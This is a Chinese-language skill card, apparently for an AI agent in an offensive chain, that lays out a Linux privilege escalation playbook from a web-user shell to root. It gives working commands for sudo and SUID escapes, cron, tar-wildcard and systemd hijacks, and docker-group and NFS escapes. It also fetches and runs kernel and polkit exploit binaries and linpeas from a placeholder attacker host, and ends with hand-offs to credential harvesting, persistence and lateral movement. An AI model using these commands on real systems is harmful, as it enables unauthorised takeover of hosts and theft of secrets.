---
name: linux-lpe
aliases: ["有SUID文件怎么提权", "sudo免密是不是能直接提", "在docker组里能不能逃出去", "内核版本老能打哪个洞"]
description: >-
  拿到低权 Linux shell（www-data / nobody / nginx / 容器内应用用户），要把它变成 uid=0 时用。触发：
  `id` 回 `uid=33(www-data)`、`sudo -n -l` 出现 `(root) NOPASSWD`、`find -perm -4000` 命中 pkexec/find/bash、
  `getcap -r /` 见 `cap_setuid+ep`、`/var/run/docker.sock` 属主 `root:docker` 且自己在 docker 组、
  `showmount -e` 见 `no_root_squash`、`uname -r` 落在 5.8–5.16 / `ldd --version` 落在 2.34–2.38。
  产出：一条 uid=0 的可复现路径（向量 + 命令 + 判据回显 + 还原命令），或一条写清"全阴"的排除清单。
group: lpe
chain_stage: ⑪ 拿权后·提权
absorbed:
  - linux-privilege-escalation（向量优先序 / 30 秒枚举 / CVE 匹配表 / glibc 分界）
  - linux-post-exploit（提权后立即收割凭据）
  - CVE-2021-4034 PwnKit / CVE-2022-0847 DirtyPipe / CVE-2021-3156 Baron Samedit / CVE-2023-4911 Looney Tunables
  - offensive-linux-privesc / dirtyfrag-linux-lpe（配置面优先于内核面）
version: 1.0.0
---

# Linux 本地提权（低权 shell → uid=0）

## 一、触发信号

- 有 shell 但 `id` 不是 0：`uid=33(www-data)`、`uid=48(apache)`、`uid=999(redis)`、`uid=1000(ubuntu)`。
- `sudo -n -l 2>&1` 出现 `(root) NOPASSWD: /usr/bin/xxx`，或 `(ALL : ALL) ALL` 但需密码。
- `find / -xdev -perm -4000 -type f` 命中超出系统基线的文件：`pkexec`、`bash`、`find`、`vim`、`cp`、`mount`、非系统路径下的自研二进制。
- `getcap -r /` 出现 `cap_setuid`、`cap_setgid`、`cap_dac_read_search`、`cap_dac_override`、`cap_sys_admin`、`cap_sys_ptrace`。
- `id | tr ',' '\n' | grep -E 'docker|lxd|disk|adm'` 有输出，且 `ls -l /var/run/docker.sock` 是 `srw-rw---- root docker`。
- `showmount -e <TARGET>` 列出导出目录，`/etc/exports` 里有 `no_root_squash`。
- `uname -r` 落在 CVE 区间（5.8–5.16.11 / 5.15.25 / 5.10.102 以下 → DirtyPipe；`ldd --version` 2.34–2.38 → Looney Tunables）。
- 反向信号（别在这卡死）：`sudo -n -l` 回 `sudo: a password is required`、`getcap` 命令不存在、`/etc/exports` 为空 → 这三条只是"没这条向量"，不是"提不了权"。

## 二、判据

| 级别 | 门槛（两条都要满足才算这一档） | 记什么 |
|---|---|---|
| `confirmed` | ① 新起一个 shell（不是原 webshell 那条连接）跑 `id` 回 `uid=0(root) gid=0(root)`；② 在这个 root 上下文里 `head -1 /etc/shadow` 回 `root:$...`（能读机密 = 不是打印出来的假 banner） | 向量 + 命令 + 两条回显 + 还原命令 |
| `unverified` | 条件成立但没走到 0：`sudo -n -l` 有项但报密码；SUID 命中 GTFOBins 但执行后 `id` 显示 `euid` 未变；PoC 跑完回显 `0` 但 `id` 仍是 www-data | 只进台账，不进战果 |
| `hint` | 只有版本线索无可用 PoC：`uname -r` 在区间但目标无 gcc、`ldd` 命中但 `/usr/bin/su` 已被发行版回补、只发现一个可写目录（不是 SUID 目录） | 记线索与"为什么没往下走" |
| `false-positive` | 看着能提、实际打不通：`(root) NOPASSWD:` 只给了 `/usr/bin/systemctl restart nginx` 这类不带 escape 的固定参数；SUID 文件属主 root 但程序自己 `setuid(getuid())`（`/usr/bin/passwd` 这类）；`cap_dac_read_search` 在带 `nosuid`/`noexec` 的挂载点上；docker.sock 存在但自己不在 docker 组且无写权限；NFS 导出目录没有 `no_root_squash` | 写清排除理由，防止下一轮重打 |

硬门槛：**root 上下文要能读 `/etc/shadow`**。只凭 exploit 自己打印 `uid=0` 一律按 `unverified` 记。

## 三、命令

### 3.1 一把梭枚举（60 秒内跑完，输出全存下来）

```bash
id; hostname; uname -a; cat /etc/os-release | head -3; ldd --version | head -1; sudo -V | head -1
sudo -n -l 2>&1 | head -30
find / -xdev -perm -4000 -type f 2>/dev/null          # -xdev 会漏独立挂载的 /usr，下面再补一遍
find /usr /opt /home /srv /www -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
id | tr ',' '\n' | grep -E 'docker|lxd|disk|adm'; ls -l /var/run/docker.sock 2>/dev/null
cat /etc/exports 2>/dev/null; cat /etc/fstab 2>/dev/null | grep -Ei 'nfs|nosuid'
ls -la /etc/cron.d /var/spool/cron/crontabs 2>/dev/null; crontab -l 2>/dev/null
find /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system -writable -type f 2>/dev/null
```

存证：`bash -c '<上面全部>' > /tmp/.e 2>&1; base64 -w0 /tmp/.e` 再拉回本地，避免在目标重复跑。

### 3.2 sudo（判据最快的一条路）

```bash
sudo -n -l 2>&1 | grep -E 'NOPASSWD|SETENV|env_keep'
sudo find / -maxdepth 0 -exec /bin/sh \; -quit                    # find 在 GTFOBins
sudo vim -c ':!/bin/sh' ; sudo awk 'BEGIN{system("/bin/sh")}'      # vim / awk
sudo env /bin/sh                                                    # env
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
sudo -u#-1 /bin/sh -c id                                           # CVE-2019-14287，sudo < 1.8.28
sudoedit /etc/hosts                                                # CVE-2023-22809，需 EDITOR 注入
id                                                                 # 判据：uid=0(root)
```

### 3.3 SUID 与 capabilities

```bash
ls -l $(find / -xdev -perm -4000 -type f 2>/dev/null) 2>/dev/null | awk '{print $1,$3,$4,$9}'
/bin/bash -p -c 'id'                                       # bash 是 SUID 时
/usr/bin/find . -exec /bin/sh -p \; -quit                  # find 是 SUID 时
getcap -r / 2>/dev/null | grep -E 'cap_(setuid|setgid|dac_read_search|dac_override|sys_admin)'
/usr/bin/python3 -c 'import os;os.setuid(0);os.system("/bin/sh -p")'   # cap_setuid+ep
/usr/bin/tar -czf /tmp/.s.tgz /etc/shadow 2>/dev/null && tar -xzf /tmp/.s.tgz -O etc/shadow | head -1  # cap_dac_read_search
strings /opt/app/bin/svc | grep -E '^/(sh|bash|id|cp|chmod)$'   # 自研 SUID 里的相对调用
mkdir -p /tmp/.p && printf '#!/bin/sh\n/bin/sh -p\n' > /tmp/.p/id && chmod +x /tmp/.p/id
PATH=/tmp/.p:$PATH /opt/app/bin/svc                              # 命中相对调用 → PATH 劫持
```

判据：`getcap` 输出含 `+ep` 才可执行；`id` 回 `euid=0`；读 `/etc/shadow` 成功。

### 3.4 cron / systemd

```bash
find /etc/cron* /var/spool/cron -writable 2>/dev/null            # 可写即 root 定时器
printf 'SHELL=/bin/bash\nPATH=/usr/bin:/bin\n* * * * * root cp /bin/bash /tmp/.b; chmod 4755 /tmp/.b\n' > /etc/cron.d/.cache 2>&1
sleep 65; ls -l /tmp/.b                                          # 判据：-rwsr-xr-x root root
cd /var/www/html/uploads && printf '#!/bin/sh\nchmod 4755 /bin/bash\n' > s.sh && chmod +x s.sh
touch -- '--checkpoint=1' '--checkpoint-action=exec=sh s.sh'      # cron 里 tar czf backup.tar * 的通配注入
systemctl show <SVC> -p User -p ExecStart --no-pager              # User 为空 = 以 root 跑
ls -l $(systemctl show <SVC> -p ExecStart --value | sed 's/.*path=//;s/ ;.*//')   # ExecStart 指向的脚本是否可写
cp /etc/systemd/system/<SVC>.service /tmp/.svc.bak
sed -i 's|^ExecStart=.*|ExecStart=/bin/bash -c "cp /bin/bash /tmp/.b2; chmod 4755 /tmp/.b2"|' /etc/systemd/system/<SVC>.service
systemctl daemon-reload && systemctl restart <SVC>; ls -l /tmp/.b2
```

判据：root 属主的 SUID 副本落地 + `-p` 起 shell 后 `id` = 0；`daemon-reload` 漏了则会 false-positive（报错也看不出）。

### 3.5 docker 组 / NFS

```bash
docker version --format '{{.Server.Version}}' 2>&1 | head -3      # 有 Server 段 = socket 权限到手
docker run --rm -v /:/h alpine chroot /h /bin/sh -c 'id; head -1 /etc/shadow'
docker run --rm --privileged -v /:/h alpine cat /h/etc/shadow     # 无 alpine 时用本机已有镜像 ID
showmount -e <TARGET>                                             # 攻击机侧，判 no_root_squash
mkdir -p /mnt/.n && mount -t nfs <TARGET>:/data /mnt/.n -o nolock
cp /bin/bash /mnt/.n/.b && chmod 4755 /mnt/.n/.b
/data/.b -p -c id                                                 # 目标侧执行，判据 euid=0
```

判据：`docker version` 出现 `Server:`；容器内 `id`=0 且能读宿主 `/etc/shadow`；NFS 侧 `ls -l /data/.b` 为 `-rwsr-xr-x root root`。

### 3.6 内核 / 用户态 CVE（放最后，会崩机）

```bash
uname -r; cat /proc/version; sysctl -n kernel.unprivileged_userns_clone 2>/dev/null
sysctl -n user.max_user_namespaces 2>/dev/null
dpkg -l 'linux-image*' 2>/dev/null | awk '/^ii/{print $2,$3}'; rpm -q kernel 2>/dev/null
ls -l /usr/bin/pkexec; pkexec --version 2>/dev/null                # PwnKit：polkit 0.105–0.120
curl -fsSL http://<VPS>/PoC/PwnKit -o /tmp/.pk && chmod +x /tmp/.pk && /tmp/.pk   # CVE-2021-4034，无参
curl -fsSL http://<VPS>/PoC/dirtypipe -o /tmp/.dp && chmod +x /tmp/.dp
/tmp/.dp /usr/bin/su                                              # CVE-2022-0847，5.8–5.16.11
curl -fsSL http://<VPS>/PoC/loot -o /tmp/.lt && GLIBC_TUNABLES=glibc.tune.hwcaps=-SSE4_2,-AVX,-AVX2 /tmp/.lt  # CVE-2023-4911
ulimit -c 0                                                       # 先关 core，别在目标留 core dump
```

判据：PoC 退出后 `id` = 0；崩机（SSH 断、`dmesg` 无回显）按 `unverified` 记并换用户态向量。

投放点：`<VPS>` 不通时从 `<COLLAB>` 取同一批 PoC —— `wget -qO- http://<COLLAB>/PoC/linpeas.sh | sh`、`curl -fsSL http://<COLLAB>/PoC/dirtypipe -o /tmp/.dp`；目标两个下载器都没有时用 `python3 -c "import urllib.request as u;open('/tmp/.dp','wb').write(u.urlopen('http://<COLLAB>/PoC/dirtypipe').read())"`。

### 补充：offensive-linux-privesc 的可执行细节

> 源卡 `hermes-skills/security/offensive-linux-privesc/SKILL.md`（19032 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**Docker Group Escape**

```bash
# Confirm group membership
id
groups

# Mount the host root filesystem
docker run -v /:/hostfs -it ubuntu /bin/bash

# Inside the container, access host filesystem
cat /hostfs/etc/shadow
chroot /hostfs /bin/bash

# Create a SUID bash on the host
cp /hostfs/bin/bash /hostfs/tmp/rootbash
chmod +s /hostfs/tmp/rootbash

# Alternative: use docker socket directly
```

**Engagement Cheatsheet**

```text
PHASE 1 -- ENUMERATE
  sudo -l                                    # First command. Always.
  id && groups                               # Docker/lxd group?
  find / -perm -4000 -type f 2>/dev/null     # SUID binaries
  getcap -r / 2>/dev/null                    # Capabilities
  cat /etc/crontab && ls -la /etc/cron.*     # Cron jobs
  ls -la /etc/passwd /etc/shadow             # File permissions
  cat /etc/exports 2>/dev/null               # NFS shares
  uname -a && cat /etc/os-release            # Kernel version

PHASE 2 -- QUICK WINS
  GTFOBins lookup for SUID/sudo binaries     # https://gtfobins.github.io
  sudo vim -c '!bash'                        # Sudo escape
```

**Automated Enumeration**

```bash
# LinPEAS -- transfer and execute
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh | tee /dev/shm/linpeas.out

# Minimal execution to reduce noise on monitored systems
./linpeas.sh -s -q 2>/dev/null | tee /dev/shm/linpeas_quiet.out

# Kernel exploit suggestion
./linux-exploit-suggester.sh --uname "$(uname -r)"

# pspy -- monitor processes without root (watches procfs)
./pspy64 -pf -i 1000 | tee /dev/shm/pspy.out
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| `id`=0 且 `/etc/shadow` 可读 | 收割 `application*.yml`/`.env`/DB 口令/私钥 | `host-credential-harvest` |
| root + 可写出网 | 长驻（cron/unit/preload/authorized_keys） | `linux-persistence` |
| root + 双网卡或内网可达 | 建隧道进内网 | `tunnel-c2` |
| root 但仍在容器内 | 逃逸到宿主（特权/挂载/cgroup/docker.sock） | 容器逃逸卡 |
| 本机 MySQL/Redis/PG 凭据 | 数据面接管 → OS 命令 | `db-privesc` |
| 只有 docker 组 | 读全部容器 env 与镜像层里的密钥 | `host-credential-harvest` |
| 全阴 | 复用 SSH 私钥/历史/known_hosts 横向 | `lateral-movement` |

## 五、常见假阴性

1. **`find / -perm -4000 -xdev` 漏 `/usr`**：`/usr`、`/home` 常是独立挂载点，`-xdev` 把它们全跳过，症状是"一个 SUID 都没有"。两个都跑：`-xdev` 一遍 + 指定 `/usr /opt /home /srv` 一遍。
2. **`getcap` 命令不存在就当没 capability**：精简镜像无 `libcap2-bin`，`getcap: command not found` 不等于没配。改 `grep Cap /proc/self/status` 解码，或 `getfattr -n security.capability -d <bin>` 读 xattr。
3. **SUID bash 不加 `-p`**：`/bin/bash -c id` 会主动丢 euid，回显 `uid=33` 只是自降权，不是漏洞失效。必须 `/bin/bash -p -c id`。
4. **`sudo -l` 回 `sudo: a password is required` 就判死**：加 `-n` 明确非交互，再从不该出现的 `/root/.bash_history`、`/var/log/auth.log`、备份的 `/etc/sudoers` 里找口令；判据要写"有规则但缺口令"= `unverified`。
5. **NFS 提权后被 `nosuid` 吃掉**：`/data` 挂载选项带 `nosuid` 时 SUID 位不生效，`ls -l` 看着是 `-rwsr-xr-x` 但执行不升权。先 `findmnt /data` 看 `nosuid`。
6. **容器里跑宿主枚举**：`find /` 命中的是镜像层，`docker.sock` 在容器内默认没挂。先 `cat /proc/1/cgroup | head -2`、`ls /.dockerenv` 判清自己在哪一层。
7. **内核 PoC 编译不过就放弃**：目标无 gcc 时在本地 `gcc -static -O2 -o poc poc.c` 交叉带过去；`musl-gcc` 可绕 glibc 版本差，别把编译失败记成漏洞不存在。

## 六、清理与留痕

- 反向还原来路：`rm -f /tmp/.b /tmp/.b2 /tmp/.p/id /var/www/html/uploads/s.sh`；`umount /mnt/.n`。
- cron：`rm -f /etc/cron.d/.cache`；`crontab -l | grep -v '<VPS>\|\.b' | crontab -`；`systemctl reload cron 2>/dev/null || systemctl reload crond`。
- systemd：`cp /tmp/.svc.bak /etc/systemd/system/<SVC>.service && systemctl daemon-reload && systemctl restart <SVC>`，删 `/tmp/.svc.bak`。
- NFS：`rm -f /data/.b`，再 `umount`，最后删本机 `/etc/systemd/system` 下任何为挂载建的 unit。
- 内核 PoC：删 `/tmp/.dp /tmp/.pk /tmp/.lt`；`ulimit -c 0` 已挡 core，`dmesg -C` 不动（别刷日志，那是运维最敏感的动作）。
- 留痕：每步写 `runs/lpe-linux.md` 一行 —— `时间 | 向量 | 命令原文 | 回显首行 | 还原命令`；截图 `id` 与 `head -1 /etc/shadow`（打码 hash 只留前缀 `root:$6$`）。
- 不留别人的账：目标上常见第三方冰蝎马/别人的 `/tmp/.x`，发现即记 `备注：非我方落地`，不当自己成果写进报告。

## 七、与相邻卡的分工

本卡只负责**把当前这台 Linux 的身份提到 0**，并把路径写成可复现的一条。提权成功后做什么（驻留、凭据、隧道、容器逃逸、数据库面）由 §四 的卡接。`linux-persistence` 管驻留，`host-credential-harvest` 管凭据，`tunnel-c2` 管进内网，`db-privesc` 管从数据库拿 OS 权限；Windows 主机走 `windows-lpe`，两卡不互抄命令。
